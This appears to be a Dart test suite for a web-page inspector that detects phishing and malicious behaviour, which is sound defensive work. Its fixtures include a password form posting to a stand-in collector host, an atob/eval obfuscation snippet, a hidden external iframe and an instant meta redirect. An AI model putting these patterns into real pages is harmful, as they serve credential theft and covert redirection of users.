import 'dart:io';

import 'package:cobra_shield/services/net_guard.dart';
import 'package:cobra_shield/services/page_behavior_inspector.dart';
import 'package:flutter_test/flutter_test.dart';

void main() {
  group('PageBehaviorInspector static HTML/JavaScript analysis', () {
    test('detects password form that posts to another host', () {
      const html = '''
        <html><body>
          <form method="post" action="https://collector.example/submit">
            <input type="password" name="password">
          </form>
        </body></html>
      ''';
      final findings = PageBehaviorInspector.analyzeDocumentForTesting(
        html,
        'https://login.example/',
      );
      expect(findings.any((f) => f.code == 'credential_form_external'), isTrue);
    });

    test(
      'detects a suspicious combination of runtime JS execution and decoding',
      () {
        const html = '''
        <html><script>
          const payload = atob('QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=');
          eval(payload);
        </script></html>
      ''';
        final findings = PageBehaviorInspector.analyzeDocumentForTesting(
          html,
          'https://site.example/',
        );
        expect(
          findings.any((f) => f.code == 'obfuscated_inline_javascript'),
          isTrue,
        );
      },
    );

    test('detects hidden external iframe and external meta refresh', () {
      const html = '''
        <html><head><meta http-equiv="refresh" content="0; url=https://next.example/"></head>
        <body><iframe src="https://frame.example/" style="display:none" width="0"></iframe></body></html>
      ''';
      final findings = PageBehaviorInspector.analyzeDocumentForTesting(
        html,
        'https://site.example/',
      );
      expect(findings.any((f) => f.code == 'hidden_external_iframe'), isTrue);
      expect(findings.any((f) => f.code == 'external_meta_redirect'), isTrue);
    });

    test('inspects supplied external script text without executing it', () {
      final findings = PageBehaviorInspector.analyzeDocumentForTesting(
        '<html><script src="https://cdn.example/app.js"></script></html>',
        'https://site.example/',
        additionalJavaScript: 'const payload = atob("encoded"); eval(payload);',
      );
      expect(
        findings.any((f) => f.code == 'obfuscated_inline_javascript'),
        isTrue,
      );
    });

    test(
      'does not call a normal dynamic navigation command malicious alone',
      () {
        const html =
            '<html><script>window.location.href = "/home";</script></html>';
        final findings = PageBehaviorInspector.analyzeDocumentForTesting(
          html,
          'https://site.example/',
        );
        expect(
          findings.any((f) => f.code == 'javascript_dynamic_navigation'),
          isTrue,
        );
        expect(findings.any((f) => f.points >= 15), isFalse);
      },
    );
  });

  group('PageBehaviorInspector bounded network reads', () {
    late HttpServer server;
    late String responseBody;

    setUp(() async {
      NetGuard.allowLoopbackForTesting = true;
      responseBody = '<html><body>ok</body></html>';
      server = await HttpServer.bind(InternetAddress.loopbackIPv4, 0);
      server.listen((request) async {
        try {
          request.response.headers.contentType = ContentType.html;
          request.response.write(responseBody);
          await request.response.close();
        } on SocketException {
          // The inspector intentionally cancels oversized responses early.
        }
      });
    });

    tearDown(() async {
      NetGuard.allowLoopbackForTesting = false;
      await server.close(force: true);
    });

    test('marks an uninspected HTTP script resource as incomplete', () async {
      responseBody = '<html><script src="/app.js"></script></html>';
      final report = await PageBehaviorInspector.inspect(
        'http://localhost:${server.port}/',
      );

      expect(report.complete, isFalse);
      expect(
        report.findings.any(
          (finding) => finding.code == 'external_script_inspection_incomplete',
        ),
        isTrue,
      );
    });

    test('marks a truncated HTML response as incomplete', () async {
      responseBody = '<html><body>${'x' * (600 * 1024)}</body></html>';
      final report = await PageBehaviorInspector.inspect(
        'http://localhost:${server.port}/',
      );

      expect(report.truncated, isTrue);
      expect(report.complete, isFalse);
      expect(
        report.findings.any(
          (finding) => finding.code == 'page_content_truncated',
        ),
        isTrue,
      );
    });
  });
}
